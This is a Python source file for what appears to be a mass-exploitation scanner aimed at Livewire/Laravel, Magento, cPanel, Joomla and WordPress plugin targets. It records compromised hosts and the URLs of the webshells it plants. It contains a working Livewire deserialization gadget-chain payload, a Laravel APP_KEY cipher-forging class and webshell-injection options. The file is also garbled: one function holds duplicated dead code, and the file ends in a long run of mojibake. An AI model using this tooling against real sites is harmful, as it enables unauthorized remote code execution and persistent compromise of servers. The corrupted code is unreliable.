#!/usr/bin/env python3
import sys
import os
import re
import json
import copy
import time
import html
import hmac
import signal
import struct
import zlib
import socket
import hashlib
import logging
import binascii
import random
import string
import base64
import io
import zipfile
import argparse
import threading
import queue as _queue
import urllib.parse
from datetime import datetime, timezone
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urljoin, urlparse as _urlparse
from dataclasses import dataclass
from enum import Enum
from typing import Optional, Tuple
import warnings
try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass
warnings.filterwarnings('ignore')
logging.root.setLevel(logging.CRITICAL)

try:
    sys.stdout.reconfigure(encoding='utf-8', errors='replace')
    sys.stderr.reconfigure(encoding='utf-8', errors='replace')
except Exception:
    pass

# ANSI color support (enabled on Windows via VT)
_C_RESET = '\033[0m'
_C_BOLD = '\033[1m'
_C_DIM = '\033[2m'
_C_RED = '\033[91m'
_C_GREEN = '\033[92m'
_C_YELLOW = '\033[93m'
_C_BLUE = '\033[94m'
_C_MAGENTA = '\033[95m'
_C_CYAN = '\033[96m'
_C_WHITE = '\033[97m'
_C_BG_RED = '\033[101m'
_C_BG_GREEN = '\033[102m'
_C_BG_YELLOW = '\033[103m'
_C_BG_BLUE = '\033[104m'
_C_BG_MAGENTA = '\033[105m'
_C_BG_CYAN = '\033[106m'
_C_BLACK = '\033[30m'
_C_GRAY = '\033[90m'
if os.name == 'nt':
    try:
        import ctypes
        _k = ctypes.windll.kernel32
        _k.SetConsoleMode(_k.GetStdHandle(-11), 7)
        _k.SetConsoleMode(_k.GetStdHandle(-12), 7)
    except Exception:
        pass
_CRYPTO_OK = False
try:
    from Crypto.Cipher import AES as _AES_MOD
    from Crypto.Util.Padding import pad as _aes_pad
    from Crypto import Random as _Crypto_Random
    _CRYPTO_OK = True
except Exception:
    pass
try:
    import requests
    from requests.exceptions import RequestException
except ImportError:
    print('requests required')
    sys.exit(1)

try:
    import httpx
except ImportError:
    httpx = None

_CVE_DIR = os.path.dirname(os.path.abspath(__file__))
_VULN_FILES = {'livewire': os.path.join(_CVE_DIR, 'livewire-vuln.txt'), 'magento': os.path.join(_CVE_DIR, 'magento-vuln.txt'), 'cpanel': os.path.join(_CVE_DIR, 'cpanel-vuln.txt'), 'burst': os.path.join(_CVE_DIR, 'burst-vuln.txt'), 'sppb': os.path.join(_CVE_DIR, 'sppb-vuln.txt'), 'flipper': os.path.join(_CVE_DIR, 'flipper-vuln.txt'), 'jce': os.path.join(_CVE_DIR, 'jce-vuln.txt'), 'prce': os.path.join(_CVE_DIR, 'prce-vuln.txt'), 'upgraft': os.path.join(_CVE_DIR, 'upgraft-vuln.txt'), 'hel3': os.path.join(_CVE_DIR, 'hel3-vuln.txt'), 'divi': os.path.join(_CVE_DIR, 'divi-vuln.txt'), 'astroid': os.path.join(_CVE_DIR, 'astroid-vuln.txt'), 'amasty': os.path.join(_CVE_DIR, 'amasty-vuln.txt'), 'cve_2024_51378': os.path.join(_CVE_DIR, 'cve-2024-51378-vuln.txt'), 'splms': os.path.join(_CVE_DIR, 'splms-vuln.txt'), 'baforms': os.path.join(_CVE_DIR, 'baforms-vuln.txt'), 'all': os.path.join(_CVE_DIR, 'all-vuln.txt')}
_save_lock = threading.Lock()
_print_lock = threading.Lock()

_LOG_STYLES = {'vuln': ('PWND', _C_BG_GREEN + _C_BLACK + _C_BOLD, _C_GREEN + _C_BOLD), 'error': ('FAIL', _C_BG_RED + _C_WHITE + _C_BOLD, _C_RED), 'warn': ('WARN', _C_BG_YELLOW + _C_BLACK + _C_BOLD, _C_YELLOW), 'ok': (' OK ', _C_BG_CYAN + _C_BLACK + _C_BOLD, _C_CYAN + _C_BOLD), 'safe': ('SAFE', _C_DIM, _C_GRAY), 'info': (' -- ', _C_BG_BLUE + _C_WHITE + _C_BOLD, _C_BLUE)}

def log(level, msg):
    ts = datetime.now().strftime('%H:%M:%S')
    name, tag_style, msg_style = _LOG_STYLES.get(level, (' -- ', _C_DIM, _C_WHITE))
    with _print_lock:
        print(f'{_C_DIM}{ts}{_C_RESET}  {tag_style} {name} {_C_RESET}  {msg_style}{msg}{_C_RESET}')

def autosave(mode, result):
    filepath = _VULN_FILES.get(mode, _VULN_FILES['all'])
    url = result.get('url') or result.get('host', '')
    shell = result.get('shell_url', '')
    if not shell and result.get('shell_path'):
        base = url.rstrip('/')
        sp = result['shell_path']
        if sp.startswith('http://') or sp.startswith('https://'):
            shell = sp
        elif sp.startswith('/'):
            shell = f'{base}{sp}'
        else:
            shell = f'{base}/{sp}'
        token = result.get('token') or result.get('sppb_token')
        if token and '?t=' not in shell and not shell.endswith('<cmd>'):
            shell = f'{shell}?t={token}&c=<cmd>'
    ts = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    line = shell if shell else url
    if shell and ' | ' not in line:
        line = shell
    with _save_lock:
        with open(filepath, 'a', encoding='utf-8') as f:
            f.write(line + '\n')

def _fmt_req_err(e) -> str:
    try:
        if isinstance(e, requests.exceptions.ConnectTimeout):
            return 'connection timed out'
        if isinstance(e, requests.exceptions.ReadTimeout):
            return 'read timed out'
        if isinstance(e, requests.exceptions.SSLError):
            return 'SSL error'
        if isinstance(e, requests.exceptions.ProxyError):
            return 'proxy error'
        if isinstance(e, requests.exceptions.TooManyRedirects):
            return 'too many redirects'
        if isinstance(e, requests.exceptions.ConnectionError):
            msg = str(e)
            if 'Connection refused' in msg:
                return 'connection refused'
            if 'getaddrinfo' in msg or 'Name or service not known' in msg or 'nodename nor servname' in msg:
                return 'DNS resolution failed'
            if 'Remote end closed connection' in msg:
                return 'connection reset'
            return 'connection error'
    except Exception:
        pass
    return str(e)


def _short_err(e) -> str:
    if e is None:
        return ''
    s = str(e)
    exc_name = ''
    if isinstance(e, Exception):
        exc_name = type(e).__name__
    low = s.lower()
    if 'nameresolutionerror' in low or 'getaddrinfo' in low or 'name or service not known' in low or 'nodename nor servname' in low or 'failed to resolve' in low or 'name resolution' in low:
        return 'DNS not found'
    if 'max retries exceeded' in low:
        if 'connecttimeouterror' in low or 'connect timeout' in low:
            return 'connection timed out'
        if 'connection refused' in low or 'actively refused' in low:
            return 'connection refused'
        if 'sssl' in low or 'certificate' in low or 'ssl' in low.split() or 'certificate verify' in low:
            return 'SSL/TLS error'
        if 'connectionreset' in low or 'connection reset' in low or 'remote end closed' in low:
            return 'connection reset'
        if 'proxy' in low:
            return 'proxy error'
        return 'connection error'
    if isinstance(e, requests.exceptions.ConnectTimeout):
        return 'connection timed out'
    if isinstance(e, requests.exceptions.ReadTimeout):
        return 'read timed out'
    if isinstance(e, requests.exceptions.SSLError):
        return 'SSL/TLS error'
    if isinstance(e, requests.exceptions.ProxyError):
        return 'proxy error'
    if isinstance(e, requests.exceptions.TooManyRedirects):
        return 'too many redirects'
    if isinstance(e, requests.exceptions.ConnectionError):
        if 'connection refused' in low or 'winerror 10061' in low or 'actively refused' in low:
            return 'connection refused'
        if 'getaddrinfo' in low or 'name or service not known' in low or 'nodename nor servname' in low or 'name resolution' in low:
            return 'DNS resolution failed'
        if 'remote end closed' in low or 'connection reset' in low:
            return 'connection reset'
        if 'timed out' in low or 'timeout' in low:
            return 'connection timed out'
        return 'connection error'
    if isinstance(e, requests.exceptions.Timeout):
        return 'timed out'
    if isinstance(e, requests.exceptions.RequestException):
        if 'timed out' in low or 'timeout' in low:
            return 'timed out'
        if 'ssl' in low or 'certificate' in low:
            return 'SSL/TLS error'
        if s:
            return s[:80]
        return 'request failed'
    if 'timed out' in low or 'timeout' in low:
        return 'timed out'
    if 'refused' in low:
        return 'connection refused'
    if 'ssl' in low or 'certificate' in low:
        return 'SSL/TLS error'
    if 'dns' in low or 'getaddrinfo' in low or 'name or service not known' in low:
        return 'DNS resolution failed'
    if 'connection' in low and ('reset' in low or 'closed' in low):
        return 'connection reset'
    if 'http' in low and ('404' in low or 'not found' in low):
        return 'not found'
    if 'http' in low and ('403' in low or 'forbidden' in low):
        return 'forbidden'
    if 'http' in low and '401' in low:
        return 'unauthorized'
    if 'http' in low and '500' in low:
        return 'server error (500)'
    short = s.split('\n')[0].strip()
    if len(short) > 80:
        short = short[:77] + '...'
    return short or exc_name or 'request failed'
    if isinstance(e, requests.exceptions.ConnectTimeout):
        return 'connection timed out'
    if isinstance(e, requests.exceptions.ReadTimeout):
        return 'read timed out'
    if isinstance(e, requests.exceptions.SSLError):
        return 'SSL/TLS error'
    if isinstance(e, requests.exceptions.ProxyError):
        return 'proxy error'
    if isinstance(e, requests.exceptions.TooManyRedirects):
        return 'too many redirects'
    if isinstance(e, requests.exceptions.ConnectionError):
        low = s.lower()
        if 'connection refused' in low or 'winerror 10061' in low or 'actively refused' in low:
            return 'connection refused'
        if 'getaddrinfo' in low or 'name or service not known' in low or 'nodename nor servname' in low or 'name resolution' in low:
            return 'DNS resolution failed'
        if 'remote end closed' in low or 'connection reset' in low:
            return 'connection reset'
        if 'timed out' in low or 'timeout' in low:
            return 'connection timed out'
        return 'connection error'
    if isinstance(e, requests.exceptions.Timeout):
        return 'timed out'
    if isinstance(e, requests.exceptions.RequestException):
        low = s.lower()
        if 'timed out' in low or 'timeout' in low:
            return 'timed out'
        if 'ssl' in low or 'certificate' in low:
            return 'SSL/TLS error'
        if s:
            return s[:80]
        return 'request failed'
    if not s:
        return name
    low = s.lower()
    if 'timed out' in low or 'timeout' in low:
        return 'timed out'
    if 'refused' in low:
        return 'connection refused'
    if 'ssl' in low or 'certificate' in low:
        return 'SSL/TLS error'
    if 'dns' in low or 'getaddrinfo' in low or 'name or service not known' in low:
        return 'DNS resolution failed'
    if 'connection' in low and ('reset' in low or 'closed' in low):
        return 'connection reset'
    if 'http' in low and ('404' in low or 'not found' in low):
        return 'not found'
    if 'http' in low and ('403' in low or 'forbidden' in low):
        return 'forbidden'
    if 'http' in low and '401' in low:
        return 'unauthorized'
    if 'http' in low and '500' in low:
        return 'server error (500)'
    short = s.split('\n')[0].strip()
    if len(short) > 80:
        short = short[:77] + '...'
    return short or name

_LIVEWIRE_VERSIONS = {'v3.0.0': 'af0b760a', 'v3.0.0-beta.1': '3605227a', 'v3.0.0-beta.10': '78f6b8d8', 'v3.0.0-beta.11': '66b543cf', 'v3.0.0-beta.2': '3605227a', 'v3.0.0-beta.3': '3605227a', 'v3.0.0-beta.4': '578b80d0', 'v3.0.0-beta.5': '777821c0', 'v3.0.0-beta.6': 'b67331b2', 'v3.0.0-beta.7': '99a05389', 'v3.0.0-beta.8': '3948ee27', 'v3.0.0-beta.9': 'fc319290', 'v3.1.0': 'c4077c56', 'v3.2.0': 'd38cabc2', 'v3.2.1': '2b77c128', 'v3.2.2': 'eaa5c323', 'v3.2.3': '8afc12b0', 'v3.2.4': '29c31048', 'v3.2.5': '8a579aa1', 'v3.2.6': 'f477dd12', 'v3.3.0': '8a199ab2', 'v3.3.1': 'f121a5df', 'v3.3.2': 'f121a5df', 'v3.3.3': 'f121a5df', 'v3.3.4': '6c8cb814', 'v3.3.5': 'e2b302e9', 'v3.4.0': 'b713ce84', 'v3.4.1': '5eee0fac', 'v3.4.10': '239a5c52', 'v3.4.11': '44144c23', 'v3.4.12': '770f7738', 'v3.4.2': '8ed4c109', 'v3.4.3': '94b2c3e6', 'v3.4.4': 'a27c4ca2', 'v3.4.5': '6b5eb707', 'v3.4.6': '6b5eb707', 'v3.4.7': 'd02a3788', 'v3.4.8': '4495682f', 'v3.4.9': '5d8beb2e', 'v3.5.0': '07f22875', 'v3.5.1': '87e1046f', 'v3.5.10': 'ec3a716b', 'v3.5.11': '36c381f7', 'v3.5.12': '38dc8241', 'v3.5.13': '4ce12f49', 'v3.5.14': '0f65591d', 'v3.5.15': 'def850b5', 'v3.5.16': 'da3bb356', 'v3.5.17': '02b08710', 'v3.5.18': '951e6947', 'v3.5.19': '13b7c601', 'v3.5.2': 'c4fc8c5d', 'v3.5.20': '13b7c601', 'v3.5.3': '7bfaddcd', 'v3.5.4': 'cc800bf4', 'v3.5.5': 'cc800bf4', 'v3.5.6': 'cc800bf4', 'v3.5.7': '923613aa', 'v3.5.8': '923613aa', 'v3.5.9': '923613aa', 'v3.6.0': '65f3e655', 'v3.6.1': '65f3e655', 'v3.6.2': 'fcf8c2ad', 'v3.6.3': 'df3a17f2', 'v3.6.4': 'df3a17f2', 'v3.7.0': 'f084fdfb', 'v3.7.1': '646f9d24', 'v3.7.2': 'a1f2ce31', 'v3.7.3': '0f6341c0'}
_LW_CHAINED_TPL = 'O:38:"Illuminate\\Broadcasting\\BroadcastEvent":4:{s:5:"dummy";O:40:"Illuminate\\Broadcasting\\PendingBroadcast":2:{s:9:"\x00*\x00events";O:31:"Illuminate\\Validation\\Validator":1:{s:10:"extensions";a:1:{s:0:"";s:[FUNCTION_LEN]:"[FUNCTION]";}}s:8:"\x00*\x00event";s:[PARAM_LEN]:"[PARAM]";}s:10:"connection";N;s:5:"queue";N;s:5:"event";O:37:"Illuminate\\Notifications\\Notification":0:{}}'

def _lw_fresh_payload():
    return {'_token': '', 'components': [{'snapshot': '', 'updates': {'TARGET': [1, [{'a': [{'__toString': 'phpversion', 'close': [[[{'chained': [_LW_CHAINED_TPL]}, {'s': 'form', 'class': 'Illuminate\\Broadcasting\\BroadcastEvent'}], 'dispatchNextJobInChain'], {'s': 'clctn', 'class': 'Laravel\\SerializableClosure\\Serializers\\Signed'}]}, {'s': 'clctn', 'class': 'GuzzleHttp\\Psr7\\FnStream'}], 'b': [{'__toString': [[[None, {'s': 'mdl', 'class': 'Laravel\\Prompts\\Terminal'}], 'exit'], {'s': 'clctn', 'class': 'Laravel\\SerializableClosure\\Serializers\\Signed'}]}, {'s': 'clctn', 'class': 'GuzzleHttp\\Psr7\\FnStream'}]}, {'class': 'League\\Flysystem\\UrlGeneration\\ShardedPrefixPublicUrlGenerator', 's': 'clctn'}]]}, 'calls': []}]}

class _CryptoVerb(Enum):
    AES256CBC = 'AES-256-CBC'

class _AESEncrypter:

    def aes_encrypt(self, value, iv, key):
        value = value.decode('utf-8')
        cipher = _AES_MOD.new(key=key, mode=_AES_MOD.MODE_CBC, IV=iv)
        pad = lambda s: s + chr(16 - len(s) % 16) * (16 - len(s) % 16)
        return cipher.encrypt(pad(value).encode('utf8'))

    def aes_decrypt(self, encrypted_value, iv, key):
        try:
            obj = _AES_MOD.new(key=key, mode=_AES_MOD.MODE_CBC, IV=iv)
            result = obj.decrypt(encrypted_value)
            result.decode('utf-8')
            return result
        except binascii.Error:
            return False
        except ValueError:
            raise ValueError('[-] Key is probably malformed or incorrect.')

class _LaravelEncrypterError(Exception):
    pass

class _LaravelEncrypter:

    def __init__(self, key=None):
        self.key = key
        self.crypto = _CryptoVerb.AES256CBC

    def retrieve_key(self, key):
        if key.startswith('base64:'):
            return base64.b64decode(key.split(':')[1])
        if len(key) == 44:
            return base64.b64decode(key)
        return key.encode()

    def encrypt(self, value_to_encrypt):
        key = self.retrieve_key(self.key)
        iv = _Crypto_Random.get_random_bytes(16)
        enc = _AESEncrypter()
        tmp = base64.b64encode(enc.aes_encrypt(base64.b64decode(value_to_encrypt), iv, key))
        b64_iv = base64.b64encode(iv).decode('ascii')
        data = {'iv': b64_iv, 'value': tmp.decode('ascii'), 'mac': hmac.new(key, (b64_iv + tmp.decode('ascii')).encode('ascii'), hashlib.sha256).hexdigest(), 'tag': ''}
        return base64.b64encode(json.dumps(data).encode('ascii'))

    def parse_laravel_cipher(self, laravel_cipher):
        laravel_cipher = urllib.parse.unquote(laravel_cipher)
        try:
            data = json.loads(base64.b64decode(laravel_cipher))
        except json.JSONDecodeError:
            raise _LaravelEncrypterError('JSON inside base64 is malformed')
        except binascii.Error:
            raise _LaravelEncrypterError('base64 laravel_cipher is malformed')
        data['value'] = base64.b64decode(data['value'])
        data['iv'] = base64.b64decode(data['iv'])
        return data

    def decrypt(self, laravel_cipher):
        data = self.parse_laravel_cipher(laravel_cipher)
        key = self.retrieve_key(self.key)
        try:
            if self.crypto.value == 'AES-256-CBC':
                enc = _AESEncrypter()
                return enc.aes_decrypt(data['value'], data['iv'], key)
        except ValueError:
            raise _LaravelEncrypterError('Key is probably malformed or incorrect.')
        return False

_lw_log_handler = logging.StreamHandler(sys.stdout)

class _LwColorFormatter(logging.Formatter):
    COLORS = {'ERROR': '', 'INFO': '', 'DEBUG': '', 'WARNING': '', 'RESET': ''}

    def format(self, record):
        color = self.COLORS.get(record.levelname, self.COLORS['RESET'])
        return f"{color}{super().format(record)}{self.COLORS['RESET']}"

_lw_log_handler.setFormatter(_LwColorFormatter('[%(levelname)s] %(message)s'))

def _lw_get_base_url(full_url):
    p = _urlparse(full_url)
    return f'{p.scheme}://{p.netloc}/'

def _lw_parse_version(version_str):
    clean = version_str.replace('v', '').split('-')[0]
    return tuple((int(x) for x in clean.split('.')))

class _LivewireExploit:

    def __init__(self, url, debug, function, param, headers, proxy_url, app_key=None, check=False, force=False, inject=False, webshell_path=None):
        self._ready = False
        self.logger = logging.getLogger('lw_exploit')
        if _lw_log_handler not in self.logger.handlers:
            self.logger.addHandler(_lw_log_handler)
        self.logger.setLevel(logging.CRITICAL)
        self.url = url
        self.start_time = time.time()
        self.detected_version = None
        self.exploit_success = False
        self.shell_url = None
        if not url.startswith(('http://', 'https://')):
            self.logger.error(f'Malformed url: {url}. Exiting')
            return
        self.base_url = _lw_get_base_url(url)
        self.function = function
        self.only_check = check
        self.force = force
        self.inject = inject
        self.webshell_path = webshell_path
        self.param = param
        self.token = None
        self.update_uri = None
        self.page_content = None
        self.livewire_versions = _LIVEWIRE_VERSIONS
        if app_key is not None:
            self.app_key = app_key
            self.laravel_encrypter = _LaravelEncrypter(app_key)
        if debug:
            self.logger.setLevel(logging.DEBUG)
        self.session = requests.Session()
        self.session.proxies.update({} if proxy_url is None else {'http': proxy_url, 'https': proxy_url})
        self.session.headers.update({} if headers is None else self._parse_headers(headers))
        self.session.verify = False
        self._ready = True

    def _parse_headers(self, header_list):
        headers = {}
        if header_list:
            for h in header_list:
                if ':' not in h:
                    continue
                key, value = h.split(':', 1)
                headers[key.strip()] = value.strip()
        return headers

    def check_livewire(self):
        return 'livewire' in self.page_content.text.lower()

    def check_livewire_version(self):
        ret = False
        for version, version_hash in self.livewire_versions.items():
            if version_hash in self.page_content.text.lower():
                self.detected_version = version
                if _lw_parse_version(version) < (3, 6, 4):
                    if 'v3.6.3' == version:
                        self.logger.warning(f'Livewire version is v3.6.3 or v3.6.4 ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã‚Â ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬ÃƒÂ¢Ã¢â‚¬Å¾Ã‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€šÃ‚Â ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¾Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€¦Ã‚Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€¦Ã‚Â¾ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã‚Â ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬ÃƒÂ¢Ã¢â‚¬Å¾Ã‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€¦Ã‚Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã¢â‚¬Â¦Ãƒâ€šÃ‚Â¡ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã¢â‚¬Â¦Ãƒâ€šÃ‚Â¾ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã‚Â ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬ÃƒÂ¢Ã¢â‚¬Å¾Ã‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€šÃ‚Â ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¾Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã¢â‚¬Â¦Ãƒâ€šÃ‚Â¡ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€šÃ‚Â¦ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¡ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã‚Â ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬ÃƒÂ¢Ã¢â‚¬Å¾Ã‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€¦Ã‚Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã‚Â¦ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¡ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã¢â‚¬Â¦Ãƒâ€šÃ‚Â¡ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€¦Ã‚Â¡ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã‚Â ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬ÃƒÂ¢Ã¢â‚¬Å¾Ã‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€šÃ‚Â ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¾Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â ÃƒÆ’Ã†â€™Ãƒâ€ 